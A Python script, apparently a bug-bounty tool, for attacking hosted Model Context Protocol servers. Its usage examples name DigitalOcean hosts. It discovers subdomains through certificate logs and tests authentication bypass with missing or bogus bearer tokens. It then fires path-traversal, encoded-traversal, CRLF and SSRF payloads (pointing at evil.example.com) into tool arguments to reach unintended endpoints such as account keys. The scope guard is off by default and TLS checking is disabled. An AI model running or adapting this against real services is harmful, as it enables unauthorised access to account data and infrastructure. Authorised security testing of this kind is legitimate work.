#!/usr/bin/env python3
"""
MCP fleet probe — hosted Model Context Protocol server testing.

No third-party dependencies (stdlib only). Read-only: GET/POST of JSON-RPC
metadata and tool calls. Never issues a write against a real resource.

Modes
-----
  fleet   <base-domain>        discover *.mcp.<domain> from crt.sh, resolve, probe
  auth    <host> [host ...]    fail-open matrix (no-header vs bogus bearer)
  tools   <host>               dump tools/list catalog to JSON
  ids     <catalog.json>       list tools with string-typed ID-like parameters
  oracle  <host> <tool> <arg>  traversal sweep, reading the constructed URL
                               out of the tool's own error text

Usage
-----
  python mcp-fleet-probe.py fleet digitalocean.com --out ./do-recon
  python mcp-fleet-probe.py auth accounts.mcp.digitalocean.com docs.mcp.digitalocean.com
  python mcp-fleet-probe.py tools accounts.mcp.digitalocean.com --out ./do-recon
  python mcp-fleet-probe.py ids ./do-recon/catalog-accounts.json
  python mcp-fleet-probe.py oracle doks.mcp.digitalocean.com doks-get-kubeconfig ClusterID

Ethics: only run this against hosts that are in an authorized program's scope.
Never persist credentials. Confirm the constructed URL from error text rather
than firing destructive verbs at real resources.
"""

import argparse
import concurrent.futures
import json
import os
import re
import socket
import ssl
import sys
import urllib.error
import urllib.request

# Program scope guard: set to a substring that every target host must contain.
# Leave as None to allow anything (you must have confirmed scope yourself).
SCOPE_MUST_CONTAIN = None

CTX = ssl._create_unverified_context()
UA = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    "Accept": "application/json, text/event-stream, */*",
    "Content-Type": "application/json",
}
BOGUS_TOKENS = ["zzz", "a", "0", "null", "NULL", "{}", "[]", "undefined", "true"]


def guard(host):
    if SCOPE_MUST_CONTAIN and SCOPE_MUST_CONTAIN not in host:
        raise SystemExit(
            f"REFUSED: {host} is outside the configured scope guard "
            f"({SCOPE_MUST_CONTAIN!r}). Confirm scope before probing."
        )


def http(url, body=None, token=None, timeout=20, method=None):
    """Return (status, headers, body_text). token=None omits the header entirely."""
    h = dict(UA)
    if token is not None:
        h["Authorization"] = f"Bearer {token}"
    data = body.encode() if isinstance(body, str) else body
    try:
        req = urllib.request.Request(url, data=data, headers=h, method=method)
        r = urllib.request.urlopen(req, timeout=timeout, context=CTX)
        return r.status, dict(r.headers), r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001 - report transport errors verbatim
        return None, {}, f"ERR {type(e).__name__}: {str(e)[:120]}"


def rpc(method, params=None, rid=1):
    payload = {"jsonrpc": "2.0", "id": rid, "method": method}
    if params is not None:
        payload["params"] = params
    return json.dumps(payload)


def unwrap(text):
    """Strip SSE framing and pull the JSON-RPC result text out."""
    text = text.replace("event: message\n", "").replace("data: ", "").strip()
    try:
        d = json.loads(text)
    except Exception:  # noqa: BLE001
        return text
    res = d.get("result") or {}
    if isinstance(res, dict) and res.get("content"):
        return " ".join(
            c.get("text", "") for c in res["content"] if isinstance(c, dict)
        )
    return text


# --------------------------------------------------------------------------- #
# modes
# --------------------------------------------------------------------------- #

def mode_fleet(base, out):
    """Discover the MCP fleet from crt.sh and probe each host."""
    os.makedirs(out, exist_ok=True)
    hosts = set()
    for query in (f"%.mcp.{base}", f"%.{base}"):
        st, _, body = http(
            f"https://crt.sh/?q={urllib.parse.quote(query)}&output=json", timeout=60
        )
        if st != 200:
            print(f"  crt.sh [{query}] -> {st} (retry later; it rate-limits hard)")
            continue
        try:
            for entry in json.loads(body):
                for name in entry.get("name_value", "").split("\n"):
                    name = name.strip().lower().lstrip("*.")
                    if name.endswith(f".mcp.{base}") or name == f"mcp.{base}":
                        hosts.add(name)
        except Exception as e:  # noqa: BLE001
            print(f"  parse error for {query}: {e}")

    hosts = sorted(hosts)
    print(f"discovered {len(hosts)} candidate MCP hosts")
    with open(os.path.join(out, "subdomains-mcp.txt"), "w") as fh:
        fh.write("\n".join(hosts))

    # resolve + auth matrix
    rows = []
    for host in hosts:
        guard(host)
        try:
            socket.getaddrinfo(host, 443)
        except Exception:  # noqa: BLE001
            rows.append({"host": host, "dns": False})
            continue
        no_auth, _, _ = http(f"https://{host}/mcp", rpc("initialize", {
            "protocolVersion": "2024-11-05", "capabilities": {},
            "clientInfo": {"name": "probe", "version": "1"}}), token=None)
        bogus, _, _ = http(f"https://{host}/mcp", rpc("initialize", {
            "protocolVersion": "2024-11-05", "capabilities": {},
            "clientInfo": {"name": "probe", "version": "1"}}), token="zzz")
        verdict = ""
        if no_auth == 200:
            verdict = "NO AUTH AT ALL"
        elif bogus == 200:
            verdict = "FAIL-OPEN"
        rows.append({"host": host, "dns": True, "no_auth": no_auth,
                     "bogus": bogus, "verdict": verdict})
        print(f"  {host:48s} no-auth={no_auth} bogus={bogus} {verdict}")

    path = os.path.join(out, "auth-matrix.json")
    with open(path, "w") as fh:
        json.dump(rows, fh, indent=1)
    n_fail = sum(1 for r in rows if r.get("verdict") == "FAIL-OPEN")
    n_open = sum(1 for r in rows if r.get("verdict") == "NO AUTH AT ALL")
    print(f"\nfail-open: {n_fail} | no-auth-at-all: {n_open} | total: {len(rows)}")
    print(f"written: {path}")
    print("\nNEXT: for every FAIL-OPEN host, run the `tools` and `oracle` modes,")
    print("and remember tools/list 200 alone is NOT a finding — prove handler")
    print("execution with an invalid argument (see SKILL.md §4).")


def mode_auth(hosts):
    print(f"{'HOST':48s} {'NO-AUTH':>8s} {'BOGUS':>6s}")
    for host in hosts:
        guard(host)
        init = rpc("initialize", {
            "protocolVersion": "2024-11-05", "capabilities": {},
            "clientInfo": {"name": "probe", "version": "1"}})
        no_auth, _, _ = http(f"https://{host}/mcp", init, token=None)
        bogus, _, _ = http(f"https://{host}/mcp", init, token="zzz")
        print(f"{host:48s} {str(no_auth):>8s} {str(bogus):>6s}")

    print("\n-- accepted/rejected value matrix (first reachable host) --")
    for host in hosts:
        guard(host)
        init = rpc("initialize", {
            "protocolVersion": "2024-11-05", "capabilities": {},
            "clientInfo": {"name": "probe", "version": "1"}})
        st, _, _ = http(f"https://{host}/mcp", init, token=None)
        if st is None:
            continue
        for tok in BOGUS_TOKENS:
            s, _, _ = http(f"https://{host}/mcp", init, token=tok)
            print(f"  Bearer {tok:<12s} -> {s}")
        break


def mode_tools(host, out):
    guard(host)
    os.makedirs(out, exist_ok=True)
    st, _, body = http(f"https://{host}/mcp", rpc("tools/list", {}), token="zzz")
    print(f"tools/list [{st}]")
    if st != 200:
        print(body[:300])
        return
    try:
        d = json.loads(body.replace("event: message\ndata: ", "").strip())
    except Exception:  # noqa: BLE001
        print(body[:300])
        return
    tools = (d.get("result") or {}).get("tools", [])
    path = os.path.join(out, f"catalog-{host.split('.')[0]}.json")
    with open(path, "w") as fh:
        json.dump(d, fh, indent=1)
    print(f"{len(tools)} tools -> {path}")

    ids = []
    for t in tools:
        props = (t.get("inputSchema") or {}).get("properties") or {}
        for k, v in props.items():
            if v.get("type") == "string" and re.search(r"(id|name|uuid|key)$", k, re.I):
                ids.append((t["name"], k))
    print(f"string-typed ID-like params (traversal candidates): {len(ids)}")
    for name, k in ids[:40]:
        print(f"  {name}  <- {k}")
    if len(ids) > 40:
        print(f"  ... and {len(ids) - 40} more")


def mode_ids(catalog_path):
    d = json.load(open(catalog_path))
    tools = (d.get("result") or {}).get("tools", [])
    found = 0
    for t in tools:
        props = (t.get("inputSchema") or {}).get("properties") or {}
        hits = [k for k, v in props.items()
                if v.get("type") == "string" and re.search(r"(id|name|uuid|key)$", k, re.I)]
        if hits:
            found += 1
            print(f"{t['name']:40s} {hits}")
    print(f"\n{found}/{len(tools)} tools expose a string-typed ID-like parameter")


def mode_oracle(host, tool, arg):
    """Sweep traversal payloads, reading the constructed URL from error text."""
    guard(host)
    payloads = [
        "../../account",
        "../../../account",
        "../../account/keys",
        "../../regions",
        "../../1-clicks#",          # '#' neutralises the tool's own path suffix
        "../../../v2/account/keys#",
        "..%2f..%2faccount",
        "%2e%2e/%2e%2e/account",
        "....//....//account",
        "abc%0d%0aX-Injected:%20yes",   # CRLF
        "//evil.example.com#",          # SSRF host substitution
        "https://evil.example.com#",
        "@evil.example.com#",
    ]
    print(f"tool={tool} arg={arg} host={host}\n")
    for p in payloads:
        st, _, body = http(
            f"https://{host}/mcp",
            rpc("tools/call", {"name": tool, "arguments": {arg: p}}),
            token="zzz",
        )
        text = unwrap(body)
        m = re.search(r"(https?://[^\s\"\\)]*)", text)
        status = re.search(r":\s*(\d{3})\s", text)
        url = m.group(1) if m else "(no URL echoed)"
        code = status.group(1) if status else "?"
        print(f"  {p:34s} -> [{code}] {url}")
        if '"slug"' in text or '"droplet"' in text or len(text) > 300:
            print(f"      !! BODY RETURNED: {text[:180]!r}")
    print("\nNOTE: the '# suffix' rows are the interesting ones. If a row returns a")
    print("body from an endpoint the tool was never meant to reach, that is")
    print("arbitrary endpoint selection — write it up (SKILL.md §6).")
    print("SSRF/CRLF rows failing is the EXPECTED negative result; report it as such.")


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="mode", required=True)

    p = sub.add_parser("fleet"); p.add_argument("base"); p.add_argument("--out", default=".")
    p = sub.add_parser("auth"); p.add_argument("hosts", nargs="+")
    p = sub.add_parser("tools"); p.add_argument("host"); p.add_argument("--out", default=".")
    p = sub.add_parser("ids"); p.add_argument("catalog")
    p = sub.add_parser("oracle"); p.add_argument("host"); p.add_argument("tool"); p.add_argument("arg")

    a = ap.parse_args()
    if a.mode == "fleet":
        mode_fleet(a.base, a.out)
    elif a.mode == "auth":
        mode_auth(a.hosts)
    elif a.mode == "tools":
        mode_tools(a.host, a.out)
    elif a.mode == "ids":
        mode_ids(a.catalog)
    elif a.mode == "oracle":
        mode_oracle(a.host, a.tool, a.arg)


if __name__ == "__main__":
    import urllib.parse  # noqa: E402  (used by mode_fleet)
    sys.exit(main())
